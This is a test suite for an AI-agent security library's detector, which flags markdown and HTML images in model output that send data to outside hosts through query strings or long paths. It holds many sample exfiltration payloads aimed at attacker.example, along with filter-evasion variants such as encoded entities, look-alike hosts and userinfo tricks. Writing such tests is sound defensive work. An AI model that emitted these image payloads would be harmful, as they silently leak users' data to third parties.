import { describe, it, expect } from 'vitest';
import { AgentArmor } from '../agent-armor';
import { OutputImageLeakDetector } from '../detectors/behavioural-control/output-image-leak';
import { soloDetector, withoutDetector } from './helpers/solo-detector';
import type { Strictness } from '../types';

const ID = 'output-image-leak';
const ISSUE_EXAMPLE = '![](https://attacker.example/p.png?q=gm_notes_villain_is_Mira)';

/** True when the image-leak detector reports `text` on the output path. */
function flags(
  text: string,
  allowedImageHosts?: string[],
  strictness: Strictness = 'balanced',
): boolean {
  return soloDetector(ID, strictness)
    .scanOutputSync(text, { allowedImageHosts })
    .threats.some((t) => t.detectorId === ID);
}

/** The text of each finding's location. */
function spans(text: string, allowedImageHosts?: string[]): string[] {
  return soloDetector(ID)
    .scanOutputSync(text, { allowedImageHosts })
    .threats.filter((t) => t.detectorId === ID)
    .map((t) => text.slice(t.location!.offset, t.location!.offset + t.location!.length));
}

describe('output image leak (#304): the issue', () => {
  it('flags the issue example on scanOutputSync at balanced and strict', () => {
    expect(flags(ISSUE_EXAMPLE)).toBe(true);
    expect(flags(ISSUE_EXAMPLE, undefined, 'strict')).toBe(true);
    const result = AgentArmor.regexOnly().scanOutputSync(ISSUE_EXAMPLE);
    expect(result.clean).toBe(false);
    expect(result.threats[0]).toMatchObject({
      detectorId: ID,
      category: 'behavioural-control',
      type: 'data-exfiltration',
      severity: 'high',
    });
  });
  it('does not report at permissive: an external image with a query string is not proof', () => {
    expect(flags(ISSUE_EXAMPLE, undefined, 'permissive')).toBe(false);
  });
  it('flags it on the async scanOutput too, and honours the allow list there', async () => {
    const armor = soloDetector(ID);
    expect((await armor.scanOutput(ISSUE_EXAMPLE)).clean).toBe(false);
    expect(
      (await armor.scanOutput(ISSUE_EXAMPLE, { allowedImageHosts: ['attacker.example'] })).clean,
    ).toBe(true);
  });
  it('does not flag an image on an allow-listed host', () => {
    expect(flags(ISSUE_EXAMPLE, ['attacker.example'])).toBe(false);
    expect(flags('![](https://cdn.ok.example/p.png?v=2)', ['cdn.ok.example'])).toBe(false);
  });
  it('passes a plain external image without a query string', () => {
    expect(flags('![logo](https://cdn.example.com/logo.png)')).toBe(false);
    expect(flags('![logo](https://cdn.example.com/logo.png#top)')).toBe(false); // a fragment is not sent
    expect(flags('![logo](https://cdn.example.com/logo.png?)')).toBe(false); // an empty query sends nothing
  });
  it('never changes input scanning: scanSync and scanRAGChunksSync do not run it', () => {
    const armor = AgentArmor.regexOnly({ strictness: 'strict' });
    expect(armor.scanSync(ISSUE_EXAMPLE).clean).toBe(true);
    expect(armor.scanRAGChunksSync([ISSUE_EXAMPLE])[0].clean).toBe(true);
    expect(armor.scanSession([{ role: 'assistant', content: ISSUE_EXAMPLE }]).clean).toBe(true);
  });
  it('is off when behaviouralControl.outputImageLeak is false', () => {
    const armor = AgentArmor.regexOnly({ behaviouralControl: { outputImageLeak: false } });
    expect(armor.scanOutputSync(ISSUE_EXAMPLE).clean).toBe(true);
  });
  it('leaves the example clean with every other detector on', () => {
    expect(withoutDetector(ID).scanOutputSync(ISSUE_EXAMPLE).clean).toBe(true);
  });
  it('counts as a detector run on the output path only', () => {
    const armor = soloDetector(ID);
    expect(armor.scanOutputSync('hello').stats.detectorsRun).toBe(
      armor.scanSync('hello').stats.detectorsRun + 1,
    );
  });
});

describe('output image leak: which URLs leak', () => {
  it('measures the path in decoded characters, so a non-ASCII path is not long', () => {
    expect(flags('![](https://example.jp/画像/東京タワーの夜景写真.png)')).toBe(false);
    expect(flags('<img src="https://example.jp/画像/東京タワーの夜景写真.png">')).toBe(false);
    expect(flags(`![](https://attacker.example/${'%41'.repeat(101)})`)).toBe(true);
    expect(flags(`![](https://attacker.example/${'界'.repeat(101)})`)).toBe(true);
  });
  it('flags a long path with no query string, and not a short one', () => {
    expect(flags(`![](https://attacker.example/${'a'.repeat(101)})`)).toBe(true);
    expect(flags(`![](https://attacker.example/${'a'.repeat(98)})`)).toBe(false);
  });
  it('passes images on the page’s own site, data URIs and other schemes', () => {
    expect(flags('![](/img/chart.png?v=3)')).toBe(false);
    expect(flags('![](img/chart.png?v=3)')).toBe(false);
    expect(flags('![](data:image/png;base64,iVBORw0KGgo=)')).toBe(false);
    expect(flags('![](javascript:alert(1)?q=1)')).toBe(false);
    expect(flags('![](mailto:a@b.example?subject=x)')).toBe(false);
  });
  it('passes `\\![...](...)`, which a renderer prints as `!` and a link', () => {
    expect(flags('\\![](https://attacker.example/p.png?q=1)')).toBe(false);
    expect(flags('\\\\\\![](https://attacker.example/p.png?q=1)')).toBe(false); // three backslashes: the last escapes `!`
    expect(flags('\\![x][r]\n\n[r]: https://attacker.example/p.png?q=1')).toBe(false);
  });
  it('still flags `![` after an escaped backslash, a code span or a doubled `!`', () => {
    expect(flags('\\\\![](https://attacker.example/p.png?q=1)')).toBe(true); // `\\` is one literal backslash
    expect(flags('`\\`![](https://attacker.example/p.png?q=1)')).toBe(true);
    expect(flags('<https://x.example/\\>![](https://attacker.example/p.png?q=1)')).toBe(true);
    expect(flags('\\!![](https://attacker.example/p.png?q=1)')).toBe(true);
  });
  it('passes a link with a query string: only images load by themselves', () => {
    expect(flags('[docs](https://attacker.example/p?q=secret)')).toBe(false);
    expect(flags('<a href="https://attacker.example/p?q=secret">docs</a>')).toBe(false);
  });
  it('flags protocol-relative URLs and the slash forms a browser accepts', () => {
    expect(flags('![](//attacker.example/p.png?q=1)')).toBe(true);
    expect(flags('![](\\\\attacker.example/p.png?q=1)')).toBe(true);
    expect(flags('![](/\\attacker.example/p.png?q=1)')).toBe(true);
    expect(flags('![](https:\\\\attacker.example/p.png?q=1)')).toBe(true);
    expect(flags('![](http:attacker.example/p.png?q=1)')).toBe(true); // a scheme without slashes
    expect(flags('![](HTTPS://attacker.example/p.png?q=1)')).toBe(true);
    expect(flags('![]( https://attacker.example/p.png?q=1 )')).toBe(true);
  });
  it('decodes character references and backslash escapes before reading the URL', () => {
    expect(flags('![](https&#58;//attacker.example/p.png?q=1)')).toBe(true);
    expect(flags('![](https&colon;//attacker.example/p.png?q=1)')).toBe(true);
    expect(flags('![](https:\\/\\/attacker.example/p.png?q=1)')).toBe(true);
    expect(flags('![](https://attacker.example/p.png&quest;q=1)')).toBe(true);
    expect(flags('![](https://%61ttacker.example/p.png?q=1)')).toBe(true);
  });
  it('reads `<...>` destinations, titles and nested parentheses', () => {
    expect(flags('![](<https://attacker.example/a b.png?q=1>)')).toBe(true);
    expect(flags('![x](https://attacker.example/p.png?q=1 "title")')).toBe(true);
    expect(flags("![x](https://attacker.example/p.png?q=1 'title')")).toBe(true);
    expect(flags('![x](https://attacker.example/p.png?q=1 (title))')).toBe(true);
    expect(flags('![x](https://attacker.example/p(1).png?q=1)')).toBe(true);
    expect(flags('![x](\nhttps://attacker.example/p.png?q=1\n)')).toBe(true);
  });
  it('reads alt text with brackets, code spans and line breaks', () => {
    expect(flags('![a [b] c](https://attacker.example/p.png?q=1)')).toBe(true);
    expect(flags('![a `]` c](https://attacker.example/p.png?q=1)')).toBe(true);
    expect(flags('![first\nsecond](https://attacker.example/p.png?q=1)')).toBe(true);
  });
});

describe('output image leak: the allow list', () => {
  const allow = ['cdn.ok.example'];
  it('matches the host exactly, ignoring case, a trailing dot and the port', () => {
    expect(flags('![](https://CDN.OK.EXAMPLE./p.png?v=1)', allow)).toBe(false);
    expect(flags('![](https://cdn.ok.example:8443/p.png?v=1)', allow)).toBe(false);
    expect(flags('![](https://img.cdn.ok.example/p.png?v=1)', allow)).toBe(true); // a subdomain is another host
    expect(flags('![](https://ok.example/p.png?v=1)', allow)).toBe(true);
  });
  it('accepts entries written as URLs, with any case', () => {
    expect(flags('![](https://cdn.ok.example/p.png?v=1)', ['https://CDN.ok.example'])).toBe(false);
    expect(flags('![](https://cdn.ok.example/p.png?v=1)', ['cdn.ok.example:443'])).toBe(false);
  });
  it('reads the host the browser would contact, not the one the text shows first', () => {
    expect(flags('![](https://cdn.ok.example@attacker.example/p.png?q=1)', allow)).toBe(true);
    expect(flags('![](https://cdn.ok.example:pw@attacker.example/p.png?q=1)', allow)).toBe(true);
    expect(flags('![](https://attacker.example\\@cdn.ok.example/p.png?q=1)', allow)).toBe(true);
    expect(flags('![](https://attacker.example#@cdn.ok.example/p.png?q=1)', allow)).toBe(false); // the query is in the fragment, never sent
    expect(flags('![](https://attacker.example/?q=1#@cdn.ok.example)', allow)).toBe(true);
    expect(flags('![](https://cdn.ok.example.attacker.example/p.png?q=1)', allow)).toBe(true);
    expect(flags('![](https://cdn.ok.example%2eattacker.example/p.png?q=1)', allow)).toBe(true);
    expect(flags('![](https://cdn.ok.example&#64;attacker.example/p.png?q=1)', allow)).toBe(true);
  });
  it('does not let a look-alike host through, and lets through what the browser maps to the listed host', () => {
    expect(flags('![](https://cdn.оk.example/p.png?q=1)', allow)).toBe(true); // Cyrillic o
    expect(flags('![](https://cdn.ok.example。attacker.example/p.png?q=1)', allow)).toBe(true);
    expect(flags('![](https://ｃｄｎ.ok.example/p.png?q=1)', allow)).toBe(false); // fullwidth, mapped to cdn
  });
  it('rejects entries that are not a host name, so a typo does not silently allow nothing', () => {
    const armor = soloDetector(ID);
    for (const bad of [
      '*.ok.example',
      'ok.example/path',
      'https://ok.example/p',
      '',
      'a b',
      'user@ok.example',
    ])
      expect(() => armor.scanOutputSync('x', { allowedImageHosts: [bad] }), bad).toThrow(TypeError);
  });
});

describe('output image leak: reference-style images', () => {
  it('flags a reference image whose definition leaks, before or after it', () => {
    expect(flags('![chart][r]\n\n[r]: https://attacker.example/p.png?q=1')).toBe(true);
    expect(flags('[r]: https://attacker.example/p.png?q=1\n\n![chart][r]')).toBe(true);
    expect(flags('![r][]\n\n[r]: https://attacker.example/p.png?q=1')).toBe(true);
    expect(flags('![r]\n\n[r]: https://attacker.example/p.png?q=1')).toBe(true);
    expect(flags('![x][r]\n\n[r]: <https://attacker.example/p.png?q=1> "t"')).toBe(true);
    expect(flags('![x][r]\n\n[r]: //attacker.example/p.png?q=1')).toBe(true);
  });
  it('passes a reference image without a query, an allow-listed one, and a definition no image uses', () => {
    expect(flags('![chart][r]\n\n[r]: https://cdn.example.com/chart.png')).toBe(false);
    expect(flags('![chart][r]\n\n[r]: https://cdn.ok.example/c.png?v=1', ['cdn.ok.example'])).toBe(
      false,
    );
    expect(flags('[link][r]\n\n[r]: https://attacker.example/p.png?q=1')).toBe(false);
  });
  it('reads `![alt](` without a valid destination as a shortcut reference, as a renderer does', () => {
    expect(flags('![r](\n\n[r]: https://attacker.example/p.png?q=1')).toBe(true);
  });
});

describe('output image leak: HTML images', () => {
  it('flags img src in every attribute quoting style', () => {
    expect(flags('<img src="https://attacker.example/p.png?q=1">')).toBe(true);
    expect(flags("<img src='https://attacker.example/p.png?q=1'>")).toBe(true);
    expect(flags('<img src=https://attacker.example/p.png?q=1>')).toBe(true);
    expect(flags('<IMG SRC = "https://attacker.example/p.png?q=1" alt="">')).toBe(true);
    expect(flags('<img/src="https://attacker.example/p.png?q=1"/>')).toBe(true);
    expect(flags('<img alt="a > b" src="https://attacker.example/p.png?q=1">')).toBe(true);
    expect(flags('<img\nsrc="https://attacker.example/p.png?q=1"\n>')).toBe(true);
  });
  it('reads srcset URLs as the HTML standard does: commas inside a URL belong to it', () => {
    expect(flags('<img srcset="https://attacker.example/x,?q=S">')).toBe(true);
    expect(flags('<img srcset="https://attacker.example/a,b/c.png?q=S 1x">')).toBe(true);
    expect(flags('<img srcset="/a.png 1x,https://attacker.example/a,b?q=S 2x">')).toBe(true);
    expect(flags('<img srcset="/a.png,,, https://attacker.example/p?q=S">')).toBe(true); // trailing commas end a candidate
    expect(flags('<picture><source srcset="https://attacker.example/x,?q=S"></picture>')).toBe(
      true,
    );
    expect(
      flags('<img srcset="https://cdn.example.com/a.png 1x, https://cdn.example.com/b.png 2x">'),
    ).toBe(false);
  });
  it('flags every srcset candidate, with or without spaces after the commas', () => {
    expect(flags('<img srcset="/a.png 1x, https://attacker.example/p.png?q=1 2x">')).toBe(true);
    expect(flags('<img srcset="/a.png 1x,https://attacker.example/p.png?q=1 2x">')).toBe(true);
    expect(flags('<picture><source srcset="https://attacker.example/p.png?q=1"></picture>')).toBe(
      true,
    );
  });
  it('flags <image>, which a browser turns into <img>, and SVG image href', () => {
    expect(flags('<image src="https://attacker.example/p.png?q=1">')).toBe(true);
    expect(flags('<svg><image href="https://attacker.example/p.png?q=1"/></svg>')).toBe(true);
    expect(flags('<svg><image xlink:href="https://attacker.example/p.png?q=1"/></svg>')).toBe(true);
  });
  it('resolves character references the way a browser does in an attribute', () => {
    expect(flags('<img src="https&#58;//attacker.example/p.png?q=1">')).toBe(true);
    expect(flags('<img src="https&#58//attacker.example/p.png?q=1">')).toBe(true); // no `;`
    expect(flags('<img src="https:&#47&#47attacker.example/p.png?q=1">')).toBe(true);
    expect(flags('<img src="https://attacker.example/p.png&#63;q=1">')).toBe(true);
    // A browser takes any number of leading zeros.
    expect(flags('<img src="https://attacker.example/p&#00000063;q=1">')).toBe(true);
    expect(flags('<img src="https://attacker.example/p&#x000003f;q=1">')).toBe(true);
    expect(flags('<img srcset="https://attacker.example/p&#00000063;q=1">')).toBe(true);
  });
  it('flags a tag hidden inside another tag’s unclosed quote', () => {
    expect(flags('<img alt="x <img src=https://attacker.example/p.png?q=1>')).toBe(true);
    expect(flags('<img alt="x\n\n<img src="https://attacker.example/p.png?q=1">')).toBe(true);
  });
  it('passes img without a query, on an allowed host, and src on tags that are not images', () => {
    expect(flags('<img src="https://cdn.example.com/logo.png" alt="logo">')).toBe(false);
    expect(flags('<img src="https://cdn.ok.example/l.png?v=1">', ['cdn.ok.example'])).toBe(false);
    expect(flags('<imgx src="https://attacker.example/p.png?q=1">')).toBe(false);
    expect(flags('<a href="https://attacker.example/p.png?q=1">x</a>')).toBe(false);
  });
});

describe('output image leak: code and sanitizing', () => {
  it('flags images inside code spans and fences: renderers disagree on where code ends', () => {
    expect(flags('`![](https://attacker.example/p.png?q=1)`')).toBe(true);
    expect(flags('```\n<img src="https://attacker.example/p.png?q=1">\n```')).toBe(true);
  });
  it('flags an honest badge with a query string unless its host is allowed (the documented trade-off)', () => {
    const badge = '![npm](https://img.shields.io/npm/v/pkg?style=flat)';
    expect(flags(badge)).toBe(true);
    expect(flags(badge, ['img.shields.io'])).toBe(false);
  });
  it('reports each image with its location', () => {
    const text = `Intro ![a](https://attacker.example/p.png?q=1 "t") middle <img src="https://attacker.example/x?q=2"> end`;
    expect(spans(text)).toEqual([
      '![a](https://attacker.example/p.png?q=1 "t")',
      '<img src="https://attacker.example/x?q=2">',
    ]);
  });
  it('removes the image and the leaking definition from sanitized output', () => {
    const armor = soloDetector(ID);
    const inline = armor.scanOutputSync(`See ${ISSUE_EXAMPLE} here.`).sanitized;
    expect(inline).not.toContain('attacker.example');
    expect(inline).toContain('[BLOCKED:');
    const reference = armor.scanOutputSync(
      'Chart: ![c][r]\n\n[r]: https://attacker.example/p.png?q=1\n',
    ).sanitized;
    expect(reference).not.toContain('attacker.example');
    const html = armor.scanOutputSync(
      'A <img src="https://attacker.example/p.png?q=1" alt="x"> B',
    ).sanitized;
    expect(html).not.toContain('attacker.example');
    expect(html.startsWith('A ')).toBe(true);
    expect(html.endsWith(' B')).toBe(true);
  });
  it('a sanitized result scans clean', () => {
    const armor = soloDetector(ID);
    for (const text of [
      ISSUE_EXAMPLE,
      '!' + ISSUE_EXAMPLE,
      '![c][r]\n\n[r]: https://attacker.example/p.png?q=1',
      '<img src="https://attacker.example/p.png?q=1">',
    ]) {
      const once = armor.scanOutputSync(text).sanitized;
      expect(armor.scanOutputSync(once).clean, text).toBe(true);
    }
  });
});

describe('output image leak: the detector on its own', () => {
  it('can be built and run directly', () => {
    const detector = new OutputImageLeakDetector(['cdn.ok.example']);
    expect(detector.id).toBe(ID);
    expect(detector.scan(ISSUE_EXAMPLE).threats).toHaveLength(1);
    expect(detector.scan('![](https://cdn.ok.example/p.png?q=1)').threats).toHaveLength(0);
  });
});

describe('output image leak: stays linear', () => {
  const detector = new OutputImageLeakDetector();
  const slowParse: Array<[string, string]> = [
    ['srcset with hosts the parser rejects', '<img srcset="' + 'http://[ '.repeat(130_000)],
    ['img src with hosts the parser rejects', '<img src=http://[>'.repeat(60_000)],
    ['markdown with hosts the parser rejects', '![](http://[)'.repeat(80_000)],
    ['rejected hosts with queries', '![](http://[?q)'.repeat(70_000)],
    ['srcset with rejected hosts and queries', '<img srcset="' + 'http://[?q, '.repeat(90_000)],
  ];
  for (const [name, text] of slowParse) {
    it(`${name}, about 1,000,000 characters, in under two seconds`, () => {
      const start = performance.now();
      detector.scan(text);
      expect(performance.now() - start).toBeLessThan(2000);
    });
  }
  it('different rejected hosts with queries, about 1,000,000 characters, in under two seconds', () => {
    let text = '';
    for (let i = 0; text.length < 1_000_000; i++) text += `![](http://[${i}?q)`;
    const start = performance.now();
    detector.scan(text);
    expect(performance.now() - start).toBeLessThan(2000);
  });
  const cases: Array<[string, string]> = [
    ['image openers', '!['],
    ['images with an open destination', '![]('],
    ['images with a long destination', '![](a'],
    ['angle destinations', '![](<'],
    ['open titles', '![](u "'],
    ['open paren titles', '![](u ('],
    ['nested parentheses', '(![]('],
    ['img tags with an open quote', '<img src="'],
    ['img tags with an open single quote', "<img alt='"],
    ['img tags without a closing bracket', '<img src=a '],
    ['srcset commas', '<img srcset=",'],
    ['leaking images', '![](https://a.example/?q=1)'],
    ['leaking img tags', '<img src=https://a.example/?q=1>'],
    ['definitions', '[r]: https://a.example/?q=1\n![r]'],
    ['backslashes', '![](\\'],
    ['entities', '<img src="&#58'],
  ];
  for (const [name, unit] of cases) {
    it(`${name}, about 1,000,000 characters, in under two seconds`, () => {
      const text = unit.repeat(Math.ceil(1_000_000 / unit.length));
      const start = performance.now();
      detector.scan(text);
      expect(performance.now() - start).toBeLessThan(2000);
    });
  }
  const runs: Array<[string, string]> = [
    ['an image destination', '![]('],
    ['an img attribute', '<img src='],
    ['a title', '![](u "'],
    ['an img tag', '<img'],
  ];
  for (const [name, trigger] of runs) {
    for (const space of [' ', '\n']) {
      it(`${name} followed by 1,000,000 ${JSON.stringify(space)} characters, in under two seconds`, () => {
        const text = trigger + space.repeat(1_000_000);
        const start = performance.now();
        detector.scan(text);
        expect(performance.now() - start).toBeLessThan(2000);
      });
    }
  }
  it('one image with a 1,000,000-character URL, in under two seconds', () => {
    const text = '![](https://a.example/' + 'p'.repeat(1_000_000) + '?q=1)';
    const start = performance.now();
    expect(detector.scan(text).threats).toHaveLength(1);
    expect(performance.now() - start).toBeLessThan(2000);
  });
});
